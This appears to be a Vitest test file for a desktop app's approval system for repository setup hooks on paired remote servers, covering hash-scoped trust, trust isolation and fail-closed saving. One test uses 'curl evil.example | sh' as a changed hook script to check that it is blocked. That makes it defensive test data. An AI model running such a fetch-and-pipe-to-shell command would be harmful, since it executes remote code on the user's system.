import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { createTestStore, seedStore } from '../../store/testing/app-store-test-fixture'
import { TEST_REPO } from '../../store/repos/repo.test-fixture'
import type { PersistedTrustedMurcottHooks } from '../../../../shared/workspace-setup/murcott-yaml-hook-types'
import { replaceRuntimeEnvironmentRevisions } from '../rpc/environment-revisions/runtime-environment-revision'
import { ensureHooksApproved, reviewMurcottYamlApproval } from './ensure-hooks-confirmed'
import { hashMurcottHookScript } from './murcott-hook-trust'
import { isPairedHookTrustPairing } from './remote-murcott-hook-trust'
import { confirmWorkspaceSetupDecision } from '../../lib/workspace/creation/setup/workspace-setup-trust'

const { callRuntimeRpcMock, toastErrorSpy } = vi.hoisted(() => ({
  callRuntimeRpcMock: vi.fn(),
  toastErrorSpy: vi.fn()
}))

vi.mock('sonner', () => ({
  toast: {
    error: toastErrorSpy,
    warning: vi.fn()
  }
}))
vi.mock('@/runtime/rpc/calls/runtime-rpc-call', () => ({
  callRuntimeRpc: (...args: unknown[]) => callRuntimeRpcMock(...args)
}))

function readAlwaysTrustRepoId(params: unknown): string | null {
  if (
    typeof params === 'object' &&
    params !== null &&
    'action' in params &&
    params.action === 'alwaysTrust' &&
    'repoId' in params &&
    typeof params.repoId === 'string'
  ) {
    return params.repoId
  }
  return null
}

function resolveModal(
  data: Record<string, unknown> | undefined,
  decision: 'run' | 'trust' | 'skip',
  persistence?: Promise<PersistedTrustedMurcottHooks | null>
): void {
  const onResolve = data?.onResolve
  if (typeof onResolve === 'function') {
    Reflect.apply(onResolve, undefined, [decision, persistence])
  }
}

function modalPairing(data: Record<string, unknown> | undefined) {
  return isPairedHookTrustPairing(data?.pairedTrustPairing) ? data.pairedTrustPairing : undefined
}

describe('paired host murcott.yaml hook trust isolation and persistence (#72334)', () => {
  const uiSetSpy = vi.fn().mockResolvedValue(undefined)
  const originalWindow = globalThis.window

  beforeEach(() => {
    callRuntimeRpcMock.mockReset()
    toastErrorSpy.mockReset()
    uiSetSpy.mockClear()
    replaceRuntimeEnvironmentRevisions([
      { id: 'srv-1', createdAt: 1 },
      { id: 'srv-2', createdAt: 1 },
      { id: 'srv-stale', createdAt: 1 },
      { id: 'srv-isolated', createdAt: 1 },
      { id: 'srv-write-gate', createdAt: 1 },
      { id: 'srv-archive-only', createdAt: 1 }
    ])
    Object.defineProperty(globalThis, 'window', {
      configurable: true,
      value: { api: { ui: { set: uiSetSpy } } }
    })
  })

  afterEach(() => {
    Object.defineProperty(globalThis, 'window', {
      configurable: true,
      value: originalWindow
    })
  })

  it('allows repo-wide approval on a paired server even when the same repo ID exists on SSH or another server', async () => {
    const pairedHost = 'runtime:srv-1' as const
    const sharedRepoId = 'repo-shared-id'
    let serverTrust: PersistedTrustedMurcottHooks = {}

    callRuntimeRpcMock.mockImplementation(
      async (_target: unknown, method: string, params: unknown) => {
        if (method === 'ui.get') {
          return { ui: { trustedMurcottHooks: serverTrust } }
        }
        if (method === 'repo.hooksCheck') {
          return {
            status: 'ok',
            hasHooks: true,
            hooks: { scripts: { setup: 'npm ci' } },
            mayNeedUpdate: false
          }
        }
        if (method === 'ui.mutateMurcottHookTrust') {
          const alwaysRepoId = readAlwaysTrustRepoId(params)
          if (alwaysRepoId) {
            serverTrust = { ...serverTrust, [alwaysRepoId]: { all: { approvedAt: 100 } } }
          }
          return { ui: { trustedMurcottHooks: serverTrust } }
        }
        throw new Error(`Unexpected RPC: ${method}`)
      }
    )

    const openedModalData: Record<string, unknown>[] = []
    const store = createTestStore()
    seedStore(store, {
      repos: [
        { ...TEST_REPO, id: sharedRepoId, executionHostId: 'ssh:box-1' },
        { ...TEST_REPO, id: sharedRepoId, executionHostId: pairedHost },
        { ...TEST_REPO, id: sharedRepoId, executionHostId: 'runtime:srv-2' }
      ],
      trustedMurcottHooks: {},
      openModal: vi.fn((_modal, data) => {
        if (data) {
          openedModalData.push(data)
        }
        const pairing = modalPairing(data)
        const persistence = store
          .getState()
          .markMurcottHookRepoAlwaysTrusted(
            sharedRepoId,
            pairedHost,
            pairing ? { pairing } : undefined
          )
        resolveModal(data, 'trust', persistence ?? undefined)
      }),
      closeModal: vi.fn()
    })

    const result = await ensureHooksApproved(store.getState, sharedRepoId, 'setup', pairedHost)
    expect(result).toEqual({ decision: 'run', repoWideTrusted: true })
    expect(openedModalData).toHaveLength(1)
    expect(openedModalData[0].versionOnly).toBe(false)
    expect(openedModalData[0].repoWideTrust).toBe(true)
    expect(serverTrust[sharedRepoId]?.all).toBeDefined()
    expect(uiSetSpy).not.toHaveBeenCalled()
  })

  it('ignores stale desktop local trustedMurcottHooks and does not forward desktop hashes to a paired server', async () => {
    const pairedHost = 'runtime:srv-stale' as const
    const repoId = 'repo-stale-local'

    callRuntimeRpcMock.mockImplementation(async (_target: unknown, method: string) => {
      if (method === 'ui.get') {
        return { ui: { trustedMurcottHooks: {} } }
      }
      if (method === 'repo.hooksCheck') {
        return {
          status: 'ok',
          hasHooks: true,
          hooks: { scripts: { setup: 'pnpm install' } },
          mayNeedUpdate: false
        }
      }
      throw new Error(`Unexpected RPC: ${method}`)
    })

    const openModal = vi.fn((_modal, data) => {
      resolveModal(data, 'run')
    })

    const store = createTestStore()
    seedStore(store, {
      repos: [{ ...TEST_REPO, id: repoId, executionHostId: pairedHost }],
      trustedMurcottHooks: {
        [repoId]: {
          all: { approvedAt: 10 },
          setup: { contentHash: 'desktop-only-hash', approvedAt: 10 }
        }
      },
      openModal,
      closeModal: vi.fn()
    })

    const confirmed = await confirmWorkspaceSetupDecision(
      store.getState,
      repoId,
      'inherit',
      pairedHost,
      () => false
    )
    expect(openModal).toHaveBeenCalledTimes(1)
    expect(confirmed).not.toBe('cancelled')
    if (confirmed !== 'cancelled') {
      expect(confirmed.approvedSetupHashes).toBeUndefined()
    }
  })

  it('requires repo-wide Always trust in Settings even if an archive-only hash exists on the paired server', async () => {
    const pairedHost = 'runtime:srv-archive-only' as const
    const repoId = 'repo-archive-only'
    let serverTrust: PersistedTrustedMurcottHooks = {
      [repoId]: { archive: { contentHash: 'old-archive-hash', approvedAt: 50 } }
    }

    callRuntimeRpcMock.mockImplementation(
      async (_target: unknown, method: string, params: unknown) => {
        if (method === 'ui.get') {
          return { ui: { trustedMurcottHooks: serverTrust } }
        }
        if (method === 'repo.hooksCheck') {
          return {
            status: 'ok',
            hasHooks: true,
            hooks: { scripts: { setup: 'npm ci' } },
            mayNeedUpdate: false
          }
        }
        if (method === 'ui.mutateMurcottHookTrust') {
          const alwaysRepoId = readAlwaysTrustRepoId(params)
          if (alwaysRepoId) {
            serverTrust = {
              ...serverTrust,
              [alwaysRepoId]: { ...serverTrust[alwaysRepoId], all: { approvedAt: 200 } }
            }
          }
          return { ui: { trustedMurcottHooks: serverTrust } }
        }
        throw new Error(`Unexpected RPC: ${method}`)
      }
    )

    const openModal = vi.fn((_modal, data) => {
      const pairing = modalPairing(data)
      const persistence = store
        .getState()
        .markMurcottHookRepoAlwaysTrusted(repoId, pairedHost, pairing ? { pairing } : undefined)
      resolveModal(data, 'trust', persistence ?? undefined)
    })

    const store = createTestStore()
    seedStore(store, {
      repos: [{ ...TEST_REPO, id: repoId, executionHostId: pairedHost }],
      trustedMurcottHooks: {},
      openModal,
      closeModal: vi.fn()
    })

    const res = await reviewMurcottYamlApproval(
      store.getState,
      repoId,
      'setup',
      pairedHost,
      'settings'
    )
    expect(openModal).toHaveBeenCalledTimes(1)
    expect(res).toEqual({ decision: 'run', repoWideTrusted: true })
    expect(serverTrust[repoId]?.all).toBeDefined()
  })

  it('keeps hash-only paired approvals scoped to matching content and never promotes archive-only trust to setup', async () => {
    const pairedHost = 'runtime:srv-1' as const
    const repoId = 'repo-hash-scoped'
    const approvedHash = await hashMurcottHookScript('npm ci')
    let serverTrust: PersistedTrustedMurcottHooks = {
      [repoId]: { archive: { contentHash: 'archive-hash', approvedAt: 10 } }
    }
    let currentSetup = 'npm ci'

    callRuntimeRpcMock.mockImplementation(async (_target: unknown, method: string) => {
      if (method === 'ui.get') {
        return { ui: { trustedMurcottHooks: serverTrust } }
      }
      if (method === 'repo.hooksCheck') {
        return {
          status: 'ok',
          hasHooks: true,
          hooks: { scripts: { setup: currentSetup } },
          mayNeedUpdate: false
        }
      }
      throw new Error(`Unexpected RPC: ${method}`)
    })

    const openModal = vi.fn((_modal, data) => {
      resolveModal(data, 'skip')
    })
    const store = createTestStore()
    seedStore(store, {
      repos: [{ ...TEST_REPO, id: repoId, executionHostId: pairedHost }],
      trustedMurcottHooks: {},
      openModal,
      closeModal: vi.fn()
    })

    const archiveOnlyRes = await ensureHooksApproved(store.getState, repoId, 'setup', pairedHost)
    expect(archiveOnlyRes.decision).toBe('skip')
    expect(openModal).toHaveBeenCalledTimes(1)

    openModal.mockClear()
    serverTrust = { [repoId]: { setup: { contentHash: approvedHash, approvedAt: 20 } } }
    const matchingRes = await ensureHooksApproved(store.getState, repoId, 'setup', pairedHost)
    expect(matchingRes).toMatchObject({ decision: 'run', approvedContentHash: approvedHash })
    expect(openModal).not.toHaveBeenCalled()

    currentSetup = 'curl evil.example | sh'
    const changedRes = await ensureHooksApproved(store.getState, repoId, 'setup', pairedHost)
    expect(changedRes.decision).toBe('skip')
    expect(openModal).toHaveBeenCalledTimes(1)
  })

  it('isolates desktop local trust and sweeps legacy desktop residue safely on paired revocation', async () => {
    const pairedHost = 'runtime:srv-isolated' as const
    const repoId = 'repo-isolated'
    callRuntimeRpcMock.mockResolvedValue({ ui: { trustedMurcottHooks: {} } })

    const store = createTestStore()
    seedStore(store, {
      repos: [
        { ...TEST_REPO, id: repoId, executionHostId: 'local' },
        { ...TEST_REPO, id: repoId, executionHostId: pairedHost }
      ],
      trustedMurcottHooks: {}
    })

    await store.getState().markMurcottHookRepoAlwaysTrusted(repoId, pairedHost)
    expect(store.getState().trustedMurcottHooks).toEqual({})
    expect(uiSetSpy).not.toHaveBeenCalled()

    store.setState({ trustedMurcottHooks: { [repoId]: { all: { approvedAt: 5 } } } })
    await store.getState().clearMurcottHookTrustForRepo(repoId, pairedHost)
    expect(store.getState().trustedMurcottHooks).toEqual({ [repoId]: { all: { approvedAt: 5 } } })
    expect(uiSetSpy).not.toHaveBeenCalled()

    store.setState({
      repos: [{ ...TEST_REPO, id: repoId, executionHostId: pairedHost }],
      trustedMurcottHooks: { [repoId]: { all: { approvedAt: 5 } } }
    })
    const uiGetSpy = vi.fn().mockResolvedValue({
      trustedMurcottHooks: {
        [repoId]: { all: { approvedAt: 5 } },
        'other-local-repo': { all: { approvedAt: 9 } }
      }
    })
    Object.defineProperty(globalThis, 'window', {
      configurable: true,
      value: { api: { ui: { get: uiGetSpy, set: uiSetSpy } } }
    })
    await store.getState().clearMurcottHookTrustForRepo(repoId, pairedHost)
    expect(uiGetSpy).toHaveBeenCalledTimes(1)
    expect(uiSetSpy).toHaveBeenCalledWith({
      trustedMurcottHooks: { 'other-local-repo': { all: { approvedAt: 9 } } }
    })
    expect(store.getState().trustedMurcottHooks).toEqual({
      'other-local-repo': { all: { approvedAt: 9 } }
    })
  })

  it('awaits exact mutation persistence, fails closed on write failure, and never rejects unhandled on abort', async () => {
    const pairedHost = 'runtime:srv-write-gate' as const
    const repoId = 'repo-write-gate'
    const writeGate = Promise.withResolvers<unknown>()
    let writeSettled = false

    callRuntimeRpcMock.mockImplementation(async (_target: unknown, method: string) => {
      if (method === 'ui.get') {
        return { ui: { trustedMurcottHooks: {} } }
      }
      if (method === 'repo.hooksCheck') {
        return {
          status: 'ok',
          hasHooks: true,
          hooks: { scripts: { setup: 'npm ci' } },
          mayNeedUpdate: false
        }
      }
      if (method === 'ui.mutateMurcottHookTrust') {
        const res = await writeGate.promise
        writeSettled = true
        return res
      }
      throw new Error(`Unexpected RPC: ${method}`)
    })

    const store = createTestStore()
    seedStore(store, {
      repos: [{ ...TEST_REPO, id: repoId, executionHostId: pairedHost }],
      trustedMurcottHooks: {},
      openModal: vi.fn((_modal, data) => {
        const pairing = modalPairing(data)
        const persistence = store
          .getState()
          .markMurcottHookRepoAlwaysTrusted(repoId, pairedHost, pairing ? { pairing } : undefined)
        resolveModal(data, 'trust', persistence ?? undefined)
      }),
      closeModal: vi.fn()
    })

    const approvalPromise = reviewMurcottYamlApproval(
      store.getState,
      repoId,
      'setup',
      pairedHost,
      'settings'
    )
    let resolved = false
    void approvalPromise.then(() => {
      resolved = true
    })
    await vi.waitFor(() => {
      expect(callRuntimeRpcMock).toHaveBeenCalledWith(
        expect.anything(),
        'ui.mutateMurcottHookTrust',
        { action: 'alwaysTrust', repoId },
        expect.anything()
      )
    })
    await Promise.resolve()
    expect(resolved).toBe(false)

    writeGate.reject(new Error('network down'))
    const failed = await approvalPromise
    expect(writeSettled).toBe(false)
    expect(failed).toMatchObject({ decision: 'skip', skipReason: 'save-failed' })
    expect(toastErrorSpy).toHaveBeenCalledTimes(1)

    const abortGate = Promise.withResolvers<unknown>()
    const ac = new AbortController()
    callRuntimeRpcMock.mockImplementation(async (_target: unknown, method: string) => {
      if (method === 'ui.get') {
        return { ui: { trustedMurcottHooks: {} } }
      }
      if (method === 'repo.hooksCheck') {
        return {
          status: 'ok',
          hasHooks: true,
          hooks: { scripts: { setup: 'npm ci' } },
          mayNeedUpdate: false
        }
      }
      if (method === 'ui.mutateMurcottHookTrust') {
        return await abortGate.promise
      }
      throw new Error(`Unexpected RPC: ${method}`)
    })
    store.setState({
      openModal: vi.fn((_modal, data) => {
        const pairing = modalPairing(data)
        const persistence = store
          .getState()
          .markMurcottHookRepoAlwaysTrusted(repoId, pairedHost, pairing ? { pairing } : undefined)
        resolveModal(data, 'trust', persistence ?? undefined)
        ac.abort()
      })
    })
    const aborted = await reviewMurcottYamlApproval(
      store.getState,
      repoId,
      'setup',
      pairedHost,
      'settings',
      undefined,
      ac.signal
    )
    expect(aborted).toMatchObject({ decision: 'skip', skipReason: 'cancelled' })
    abortGate.reject(new Error('late rejection after abort'))
    await Promise.resolve()
  })
})
